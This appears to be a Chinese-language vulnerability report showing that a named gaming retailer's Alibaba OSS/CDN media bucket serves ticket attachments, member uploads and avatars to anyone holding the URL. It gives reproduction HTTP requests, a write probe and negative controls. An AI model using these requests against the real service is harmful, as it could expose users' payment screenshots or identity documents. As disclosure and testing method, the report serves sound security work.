# 媒体桶对象级匿名可读（阿里云 OSS + CDN）：工单附件/会员上传/头像

## 结论
对象级读取**零鉴权**：无需 Cookie / Referer / 签名，知道 URL 即可读回。
CDN 与 OSS 直连两条路径都通；listing 关闭；写面 403。
key 为 128-bit 随机 → 不能批量枚举，故定 low；但泄露即长期公开。

## 前置
- 无需任何账号/Cookie/Referer/签名。
- 已知对象 key（来源：会员上传 `/app/system/upload_file`、头像 `/app/user/upload_avatar`、
  工单附件 `/upload-files?action=ticket` 返回的 URL，或工单邮件/客服聊天/日志等泄露渠道）。
- 对象命名示例（前缀随版本变化，务必从接口返回值取真实 key）：
  - `upload/<yyyymmdd>oss-<32hex>.png`
  - `store-ticket/<yyyymmdd>/<yyyymmdd>oss-<32hex>.png`
  - `user/avatar/...`

## 复现步骤

### 1) CDN 匿名读（会员上传文件）
```http
GET /upload/<date>oss-<32hex>.png HTTP/2
Host: seagm-media.seagmcdn.com
User-Agent: <常规 UA>
```
响应：
```http
HTTP/2 200
content-type: image/png
content-length: 89
x-oss-cdn-auth: success
etag: "<etag>"
access-control-allow-origin: *
cache-control: max-age=31536000
```

### 2) 工单附件匿名读（跨账号）
```http
GET /store-ticket/<date>/<date>oss-<32hex>.png HTTP/2
Host: seagm-media.seagmcdn.com
```
→ `HTTP/2 200 content-type: image/png content-length: 73`

### 3) 绕过 CDN 直连 OSS 端点
```http
GET http://seagm-media.oss-ap-southeast-1.aliyuncs.com/store-ticket/<date>/<file>.png HTTP/1.1
Host: seagm-media.oss-ap-southeast-1.aliyuncs.com
```
→ `HTTP/1.1 200 content-type: image/png content-length: 73`

上传接口下发的 `file_url` 也是明文 `http://...aliyuncs.com/...`，同样可直连读取。

### 4) 阴性对照（三条，缺一不可）
```http
# 不存在 key → 必须 404 NoSuchKey（证明 200 是真实对象，不是 catch-all）
GET /upload/<date>oss-deadbeefdeadbeefdeadbeefdeadbeef.png
→ HTTP/2 404  <Code>NoSuchKey</Code>

# 桶级列举 → 关闭
GET /?list-type=2&max-keys=10
→ HTTP/2 403 <Code>AccessDenied</Code><EC>0003-00000905</EC>

# 写面 → 关闭
PUT /aclprobe<rand>.txt
Body: <marker>
→ HTTP/2 403 <Code>AccessDenied</Code>
   <Message>You have no right to access this object because of bucket acl.</Message>
   <EC>0003-00000001</EC>      // 回读 404
# 不存在 bucket → 404 NoSuchBucket
```

## 判据
- 成立：匿名 GET 200 + 正确 content-type + `x-oss-cdn-auth: success`。
- 必须做 NoSuchKey 对照，否则 CDN 的 catch-all/默认页会造成「200 即泄露」的误报。
- 必须区分「桶可列 / 对象可读 / 桶可写」三件事：本例仅对象可读。

## 失败时的常见原因
1. key 猜错（前缀/日期/随机段都不对）→ 404 NoSuchKey，不代表不可读。
2. 只测 CDN 就下结论 → 应同时测 OSS 原生端点，二者 ACL 可能不同。
3. 用 HEAD 被边缘改写 → 用 GET 并看 body 长度。
4. 对象/桶已迁移或 CDN 回源配置变更 → 换接口返回值里的新 URL。

## 影响
- 会员上传文件、工单附件（可能含付款截图/证件等 PII）、头像均可匿名读取。
- CDN 缓存 `max-age=31536000`（1 年）+ 明文 http 直链 → 一旦 URL 泄露即长期公开，
  且对象删除后边缘缓存仍可能命中。
- 写面关闭，无公开写、无资源投毒路径。